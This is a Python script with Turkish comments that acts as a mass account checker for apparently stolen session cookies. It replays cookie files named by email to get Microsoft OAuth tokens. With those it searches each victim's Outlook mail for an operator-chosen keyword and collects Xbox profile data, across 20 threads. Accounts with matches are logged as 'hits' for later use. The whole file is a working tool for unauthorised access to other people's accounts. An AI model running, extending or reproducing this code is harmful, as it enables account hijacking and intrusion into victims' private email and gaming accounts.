import os
import sys
import re
import time
import json
import urllib.parse
import subprocess
import threading
import concurrent.futures
from pathlib import Path

# ================= OTOMATİK KURULUM =================
def install_deps():
    try:
        import curl_cffi
    except ImportError:
        print("📦 Gerekli kütüphaneler kuruluyor...")
        subprocess.check_call([sys.executable, "-m", "pip", "install", "--quiet", "curl_cffi"])

install_deps()
from curl_cffi import requests

# ================= AYARLAR =================
THREADS = 20
COOKIES_DIR = Path("cookies")
COOKIES_DIR.mkdir(exist_ok=True)

# Windows İndirilenler (Downloads) Klasörünü Bul
DOWNLOADS_DIR = Path(os.path.expanduser("~")) / "Downloads"
if not DOWNLOADS_DIR.exists():
    DOWNLOADS_DIR = Path(".") # Bulamazsa kodun yanına kaydeder

# Sonuçların kaydedileceği ana klasör (İndirilenler içinde)
RESULTS_DIR = DOWNLOADS_DIR / "Outlook_Keyword_Results"
RESULTS_DIR.mkdir(exist_ok=True)

RED = "\033[91m"; GREEN = "\033[92m"; YELLOW = "\033[93m"; BLUE = "\033[94m"
CYAN = "\033[96m"; WHITE = "\033[97m"; RESET = "\033[0m"

_lock = threading.Lock()
_counters = {"hits": 0, "dead": 0, "done": 0, "total": 0}
_seen_emails = set()

# ================= COOKIE PARSE =================
def parse_cookie_file(filepath: Path):
    cookies_dict = {}
    email = filepath.stem
    content = ""
    try:
        content = filepath.read_text(encoding="utf-8", errors="ignore")
        for line in content.splitlines():
            parts = line.strip().split("\t")
            if len(parts) >= 7:
                domain, flag, path, secure, expiry, name, value = parts[:7]
                cookies_dict[name] = value
                
        email_match = re.search(r'[\w\.-]+@[\w\.-]+\.\w+', content)
        if email_match: email = email_match.group(0).lower()
    except Exception:
        pass
    return cookies_dict, email

# ================= API İSTEKLERİ =================
def get_outlook_token(cookies_dict):
    s = requests.Session(impersonate="safari17_0")
    s.cookies.update(cookies_dict)
    s.headers.update({"User-Agent": "Mozilla/5.0"})
    oauth_url = "https://login.live.com/oauth20_authorize.srf?client_id=0000000048170EF2&redirect_uri=https://login.live.com/oauth20_desktop.srf&response_type=token&scope=service::outlook.office.com::MBI_SSL&display=touch&locale=en"
    try:
        r = s.get(oauth_url, allow_redirects=False, timeout=15)
        loc = r.headers.get("Location", "")
        if "#" in loc:
            return (urllib.parse.parse_qs(urllib.parse.urlparse(loc).fragment).get("access_token") or [""])[0]
    except Exception:
        pass
    return ""

def get_xbox_info(cookies_dict):
    res = {"gt": "N/A", "gs": "0", "mc": "Yok", "gp": "Yok"}
    s = requests.Session(impersonate="safari17_0")
    s.cookies.update(cookies_dict)
    
    oauth_url = "https://login.live.com/oauth20_authorize.srf?client_id=00000000402B5328&redirect_uri=https://login.live.com/oauth20_desktop.srf&scope=service::user.auth.xboxlive.com::MBI_SSL&display=touch&response_type=token&locale=en"
    try:
        r = s.get(oauth_url, allow_redirects=False, timeout=15)
        loc = r.headers.get("Location", "")
        ms_token = (urllib.parse.parse_qs(urllib.parse.urlparse(loc).fragment).get("access_token") or [""])[0]
        if not ms_token: return res
        
        xh = {'Content-Type': 'application/json', 'Accept': 'application/json'}
        pl = {"Properties": {"AuthMethod": "RPS", "SiteName": "user.auth.xboxlive.com", "RpsTicket": ms_token}, "RelyingParty": "http://auth.xboxlive.com", "TokenType": "JWT"}
        
        xr = s.post('https://user.auth.xboxlive.com/user/authenticate', json=pl, headers=xh, timeout=15)
        if xr.status_code == 200:
            xt = xr.json()['Token']
            uhs = xr.json()['DisplayClaims']['xui'][0]['uhs']
            xp = {"Properties": {"SandboxId": "RETAIL", "UserTokens": [xt]}, "RelyingParty": "http://xboxlive.com", "TokenType": "JWT"}
            xmr = s.post('https://xsts.auth.xboxlive.com/xsts/authorize', json=xp, headers=xh, timeout=15)
            if xmr.status_code == 200:
                xsts_token = xmr.json()['Token']
                ah = {"Authorization": f"XBL3.0 x={uhs};{xsts_token}", "x-xbl-contract-version": "2", "Accept": "application/json"}
                pr = s.get("https://profile.xboxlive.com/users/me/profile/settings?settings=Gamertag,Gamerscore", headers=ah, timeout=15)
                if pr.status_code == 200:
                    for item in pr.json().get('profileUsers', [{}])[0].get('settings', []):
                        if item.get('id') == 'Gamertag': res['gt'] = item.get('value', 'N/A')
                        elif item.get('id') == 'Gamerscore': res['gs'] = item.get('value', '0')
    except Exception:
        pass
    return res

def search_outlook_keyword(token, keyword):
    if not token: return "Mail Yetkisi Yok"
    url = f"https://outlook.office.com/api/v2.0/me/messages?$search=\"{keyword}\"&$top=1&$count=true"
    headers = {"Authorization": f"Bearer {token}", "Accept": "application/json"}
    try:
        r = requests.get(url, headers=headers, impersonate="safari17_0", timeout=15)
        if r.status_code == 200:
            data = r.json()
            if "@odata.count" in data: return f"{data['@odata.count']} eşleşme"
            elif "value" in data and len(data["value"]) > 0: return "En az 1 eşleşme"
            else: return "0 eşleşme"
        return "Hata"
    except Exception:
        return "Bağlantı Hatası"

# ================= İŞÇİ (THREAD) =================
def process_cookie_file(filepath: Path, keyword: str):
    cookies, email = parse_cookie_file(filepath)
    if not cookies:
        with _lock:
            _counters["dead"] += 1; _counters["done"] += 1
        return

    with _lock:
        if email in _seen_emails:
            return
        _seen_emails.add(email)

    # 1. Arama
    out_token = get_outlook_token(cookies)
    search_res = search_outlook_keyword(out_token, keyword)

    # 2. Xbox
    xbox_res = get_xbox_info(cookies)

    with _lock:
        _counters["done"] += 1
        
        # Eğer arama sonucu 0 DEĞİLSE veya en az 1 eşleşme varsa KAYDET
        is_hit = ("eşleşme" in search_res and "0 eşleşme" not in search_res)
        
        if is_hit:
            _counters["hits"] += 1
            
            # Klasör yapısı: Outlook_Keyword_Results / [keyword] / [email].txt
            keyword_folder = RESULTS_DIR / keyword
            keyword_folder.mkdir(exist_ok=True)
            
            safe_name = "".join(c if c.isalnum() else "_" for c in email)
            file_path = keyword_folder / f"{safe_name}.txt"
            
            with open(file_path, "w", encoding="utf-8") as f:
                f.write(f"--- HESAP BİLGİLERİ ---\n")
                f.write(f"Email: {email}\n")
                f.write(f"Aranan Kelime: {keyword}\n")
                f.write(f"Sonuç: {search_res}\n\n")
                f.write(f"--- XBOX BİLGİLERİ ---\n")
                f.write(f"Gamertag: {xbox_res['gt']}\n")
                f.write(f"Gamerscore: {xbox_res['gs']}\n")
                f.write(f"Minecraft: {xbox_res['mc']}\n")
                f.write(f"GamePass: {xbox_res['gp']}\n")
            
            print(f"{GREEN}[HIT]{RESET} {email} | '{keyword}' Sonuç: {search_res} | Xbox: {xbox_res['gt']}")
        else:
            _counters["dead"] += 1

# ================= ANA DÖNGÜ =================
def main():
    print(f"{CYAN}[*] Cookie klasörü: '{COOKIES_DIR.absolute()}'{RESET}")
    files = list(COOKIES_DIR.rglob("*.txt"))
    if not files:
        print(f"{RED}[!] Klasörde .txt dosyası bulunamadı. Lütfen çerezlerinizi 'cookies' klasörüne atın.{RESET}")
        return
        
    keyword = input(f"{YELLOW}[?]{RESET} Aranacak kelimeyi girin (örn: supercell): ").strip()
    if not keyword: 
        print(f"{RED}[!] Kelime girilmedi. Çıkılıyor.{RESET}")
        return

    _counters["total"] = len(files)
    print(f"{CYAN}[*] {len(files)} dosya bulundu. {THREADS} thread ile taranıyor...{RESET}\n")

    start_time = time.time()
    with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as executor:
        futures = {executor.submit(process_cookie_file, f, keyword): f for f in files}
        for future in concurrent.futures.as_completed(futures):
            pass

    elapsed = time.time() - start_time
    print(f"\n{CYAN}[*] Tarama tamamlandı! Süre: {elapsed:.1f} saniye{RESET}")
    print(f"{GREEN}[*] Bulunan Eşleşmeler (Hits): {_counters['hits']}{RESET}")
    print(f"{RED}[*] Geçersiz / Eşleşmeyen: {_counters['dead']}{RESET}")
    print(f"{YELLOW}[*] Sonuçlar İndirilenler klasörüne kaydedildi: {RESULTS_DIR}{RESET}")

if __name__ == "__main__":
    main()
